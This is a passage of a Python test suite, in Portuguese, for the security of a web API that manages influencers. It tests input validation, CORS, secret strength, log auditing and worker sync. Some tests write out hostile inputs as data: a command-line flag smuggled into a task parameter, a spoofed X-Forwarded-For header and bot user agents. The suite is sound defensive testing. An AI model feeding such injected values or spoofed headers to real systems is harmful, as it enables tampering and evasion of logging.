        def transport(_req: httpx.Request) -> httpx.Response:
            return httpx.Response(200, json={"ok": True, "cancelar": True})

        with httpx.Client(transport=httpx.MockTransport(transport)) as hclient:
            self.assertTrue(worker_mod._enviar_progresso(hclient, 123, 50, "rodando", {}))

    def test_sync_nao_desfaz_decisao(self) -> None:
        # Worker leu o estado em T1 (quando influ_a estava descartada)
        t_leitura = "2026-12-30T10:00:00+00:00"
        # Em T2 (> T1), humano aprovou influ_a no site
        self.fake_sb.tables["influenciadoras"][0]["status"] = "aprovada"
        self.fake_sb.tables["influenciadoras"][0]["atualizado_em"] = "2026-12-30T10:00:30+00:00"

        # Em T3, worker tenta enviar status antigo 'descartada' com lido_em=T1
        r = self.client.post(
            "/api/worker/resultados/influenciadoras",
            headers={"X-Worker-Token": self.test_settings.worker_shared_secret},
            json={
                "org_id": ORG_A,
                "lido_em": t_leitura,
                "itens": [{"username": "influ_a", "status": "descartada", "origem": "google_sheets"}],
            },
        )
        self.assertEqual(r.status_code, 200)
        self.assertEqual(self.fake_sb.tables["influenciadoras"][0]["status"], "aprovada")

    def test_corpo_chunked_acima_do_limite(self) -> None:
        def gerador_chunks():
            for _ in range(22):
                yield b"x" * (100 * 1024)  # 2.2 MB total sem Content-Length fixo

        r = self.client.post(
            "/api/auth/login",
            content=gerador_chunks(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(r.status_code, 413)

    def test_tarefa_valida_tipo_e_tetos(self) -> None:
        tok_admin, _ = self._login_completo("gabriel.gf931@gmail.com", "SenhaForte!123", ip="198.51.100.49")
        hdr = {"Authorization": f"Bearer {tok_admin}"}

        # 1. Tipo desconhecido -> 422
        r_tipo = self.client.post(
            "/api/tarefas",
            headers=hdr,
            json={"org_id": ORG_A, "modulo": "influenciadoras", "tipo_tarefa": "comando_inventado"},
        )
        self.assertEqual(r_tipo.status_code, 422)

        # 2. Quantidade de 1 bilhao -> 422
        r_qtd = self.client.post(
            "/api/tarefas",
            headers=hdr,
            json={
                "org_id": ORG_A,
                "modulo": "influenciadoras",
                "tipo_tarefa": "busca_personalizada",
                "parametros": {"quantidade": 1_000_000_000},
            },
        )
        self.assertEqual(r_qtd.status_code, 422)

        # 3. Flag injection em 'boas' (B2) -> 422
        r_flag = self.client.post(
            "/api/tarefas",
            headers=hdr,
            json={
                "org_id": ORG_A,
                "modulo": "influenciadoras",
                "tipo_tarefa": "ensinar_referencias",
                "parametros": {"boas": "--sincronizar-planilha"},
            },
        )
        self.assertEqual(r_flag.status_code, 422)

        # 4. Fila cheia (>= 20 pendentes) -> 429
        for i in range(20):
            self.fake_sb.tables["fila_tarefas"].append(
                {"id": 800 + i, "org_id": ORG_A, "status": "pendente", "criado_em": "2026-12-30T01:00:00Z"}
            )
        r_fila = self.client.post(
            "/api/tarefas",
            headers=hdr,
            json={"org_id": ORG_A, "modulo": "influenciadoras", "tipo_tarefa": "busca_hibrida"},
        )
        self.assertEqual(r_fila.status_code, 429)

    def test_extensao_sem_ponte_de_token(self) -> None:
        for arq in (ROOT / "web" / "app.js", ROOT / "extensao-chrome" / "content.js"):
            txt = arq.read_text(encoding="utf-8")
            self.assertNotIn("sonar_ext_bridge", txt)
            self.assertNotIn("SONAR_IG_SYNC_SESSAO", txt)

    # =========================================================================
    # BAIXAS (B1 a B12)
    # =========================================================================

    def test_cors_so_extensao_oficial(self) -> None:
        r_ruim = self.client.options(
            "/api/me",
            headers={
                "Origin": "chrome-extension://zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz",
                "Access-Control-Request-Method": "GET",
            },
        )
        self.assertIsNone(r_ruim.headers.get("access-control-allow-origin"))

        r_oficial = self.client.options(
            "/api/me",
            headers={
                "Origin": f"chrome-extension://{self.test_settings.chrome_extension_id}",
                "Access-Control-Request-Method": "GET",
            },
        )
        self.assertEqual(
            r_oficial.headers.get("access-control-allow-origin"),
            f"chrome-extension://{self.test_settings.chrome_extension_id}",
        )

    def test_producao_exige_segredo_forte(self) -> None:
        for invalido in ("", "curto-demais", "troque_por_outro_segredo_forte_aqui", "cheirinbao-2026"):
            cfg_ruim = Settings(app_env="production", auth_session_secret=invalido)
            with self.assertRaises(RuntimeError):
                validar_configuracao_producao(cfg_ruim)

    def test_entradas_invalidas_sem_500(self) -> None:
        tok_maria, _ = self._login_completo("maria@agencia.com", "SenhaMaria!123", ip="198.51.100.51")
        r_todas = self.client.get("/api/perfis/todas", headers={"Authorization": f"Bearer {tok_maria}"})
        self.assertEqual(r_todas.status_code, 403)

        r_uuid_ruim = self.client.get("/api/perfis/nao-e-uuid", headers={"Authorization": f"Bearer {tok_maria}"})
        self.assertEqual(r_uuid_ruim.status_code, 403)

        # Header HTTP com bytes latin-1 acentuados + chamada direta com Unicode nao-ASCII -> 403 (nunca TypeError 500)
        r_acento = self.client.post(
            "/api/worker/heartbeat",
            headers={"X-Worker-Token": "segredo-com-açúcar-é-inválido".encode("latin-1")},
            json={"worker_id": "w1", "nome_maquina": "pc"},
        )
        self.assertEqual(r_acento.status_code, 403)
        with self.assertRaises(Exception) as ctx:
            auth_mod.exigir_worker_autenticado(x_worker_token="segredo-unicode-🔥-inválido")
        self.assertEqual(getattr(ctx.exception, "status_code", None), 403)

    def test_docs_desligados_em_producao(self) -> None:
        cfg_prod = replace(self.test_settings, app_env="production")
        app_prod = main_mod.criar_app(cfg_prod)
        c_prod = TestClient(app_prod)
        self.assertEqual(c_prod.get("/docs").status_code, 404)
        self.assertEqual(c_prod.get("/openapi.json").status_code, 404)

    def test_planilha_ok_false(self) -> None:
        tok_a, _ = self._login_completo("maria@agencia.com", "SenhaMaria!123", ip="198.51.100.52")

        class _FakeResp200Erro:
            status_code = 200

            def json(self) -> dict[str, Any]:
                return {"ok": False, "erro": "chave invalida"}

        with patch.object(main_mod.httpx, "post", return_value=_FakeResp200Erro()):
            r = self.client.patch(
                f"/api/influenciadoras/{ORG_A}/20",
                headers={"Authorization": f"Bearer {tok_a}"},
                json={"status": "aprovada"},
            )
            self.assertEqual(r.status_code, 200)
            self.assertFalse(r.json()["google_sheets_atualizado"])

    def test_manifest_sem_supabase(self) -> None:
        alvos = (
            list((ROOT / "web").glob("*.js"))
            + list((ROOT / "web").glob("*.html"))
            + list((ROOT / "web").glob("*.json"))
            + list((ROOT / "extensao-chrome").glob("*.js"))
            + list((ROOT / "extensao-chrome").glob("*.html"))
            + list((ROOT / "extensao-chrome").glob("*.json"))
        )
        for arq in alvos:
            txt = arq.read_text(encoding="utf-8", errors="ignore")
            self.assertNotIn("supabase.co", txt, f"supabase.co encontrado em {arq}")
            self.assertNotIn("sb_publishable", txt, f"sb_publishable encontrado em {arq}")

        zip_ext = ROOT / "web" / "downloads" / "sonar-ig-extensao.zip"
        self.assertTrue(zip_ext.exists())
        with zipfile.ZipFile(zip_ext, "r") as zf:
            for nome in zf.namelist():
                conteudo = zf.read(nome).decode("utf-8", errors="ignore")
                self.assertNotIn("supabase.co", conteudo, f"supabase.co dentro do zip em {nome}")
                self.assertNotIn("sb_publishable", conteudo, f"sb_publishable dentro do zip em {nome}")

    def test_numeros_decimais_brasileiros(self) -> None:
        self.assertEqual(sync_bidirecional._numero_int("98,7"), 99)
        self.assertEqual(sync_bidirecional._numero_int("12.5 mil"), 12500)
        self.assertEqual(sync_bidirecional._numero_int("12,5k"), 12500)
        self.assertEqual(sync_bidirecional._numero_int("1,2 mi"), 1200000)
        self.assertEqual(sync_bidirecional._numero_int("12.345"), 12345)

    def test_auditoria_captura_ip_pais_spoofing_e_telemetria(self) -> None:
        r_falha = self.client.post(
            "/api/auth/login",
            json={
                "email": "invasor@teste.com",
                "senha": "SenhaSuperSecretaTentada123",
                "telemetria": {
                    "fuso_horario": "Europe/Moscow",
                    "tela": "1920x1080",
                    "idioma": "ru-RU",
                    "plataforma": "Win32",
                    "nucleos_cpu": 8,
                },
            },
            headers={
                "CF-Connecting-IP": "185.220.101.45",
                "X-Forwarded-For": "127.0.0.1",
                "CF-IPCountry": "DE",
                "CF-Ray": "89abcdef1234-FRA",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0",
                "Accept-Language": "ru-RU,ru;q=0.9",
            },
        )
        self.assertEqual(r_falha.status_code, 401)
        logs = self.fake_sb.tables.get("seguranca_logs_acesso", [])
        self.assertEqual(len(logs), 1)
        reg = logs[0]
        self.assertEqual(reg["evento"], "login_senha_falha")
        self.assertFalse(reg["sucesso"])
        self.assertEqual(reg["ip"], "185.220.101.45")
        self.assertEqual(reg["pais"], "DE")
        self.assertEqual(reg["email_tentado"], "invasor@teste.com")
        self.assertTrue(reg["detalhes"]["spoofing_xff_detectado"])
        self.assertEqual(reg["detalhes"]["datacenter_edge"], "FRA")
        self.assertEqual(reg["detalhes"]["telemetria_navegador"]["fuso_horario"], "Europe/Moscow")
        # Garante que a senha NUNCA aparece em nenhum campo do log
        self.assertNotIn("SenhaSuperSecretaTentada123", str(reg))

    def test_auditoria_detecta_bot_sem_token_e_lista_no_admin(self) -> None:
        r_bot = self.client.get(
            "/api/influenciadoras/todas",
            headers={
                "CF-Connecting-IP": "198.51.100.250",
                "CF-IPCountry": "US",
                "User-Agent": "python-requests/2.32.3",
            },
        )
        self.assertEqual(r_bot.status_code, 401)

        tok_admin, _ = self._login_completo("gabriel.gf931@gmail.com", "SenhaForte!123", ip="198.51.100.1")
        r_lista = self.client.get(
            "/api/admin/logs-acesso?apenas_falhas=true&busca=198.51.100.250",
            headers={"Authorization": f"Bearer {tok_admin}"},
        )
        self.assertEqual(r_lista.status_code, 200)
        dados = r_lista.json()
        self.assertEqual(len(dados["logs"]), 1)
        self.assertEqual(dados["logs"][0]["evento"], "acesso_negado_401")
        self.assertTrue(dados["logs"][0]["detalhes"]["eh_automacao_ou_ferramenta"])
        self.assertGreaterEqual(dados["resumo"]["automacoes_ou_bots"], 1)

    def test_membro_comum_nao_acessa_logs_auditoria(self) -> None:
        tok_maria, _ = self._login_completo("maria@agencia.com", "SenhaMaria!123", ip="198.51.100.2")
        r = self.client.get(
            "/api/admin/logs-acesso",
            headers={"Authorization": f"Bearer {tok_maria}"},
        )
        self.assertEqual(r.status_code, 403)


if __name__ == "__main__":
    unittest.main()
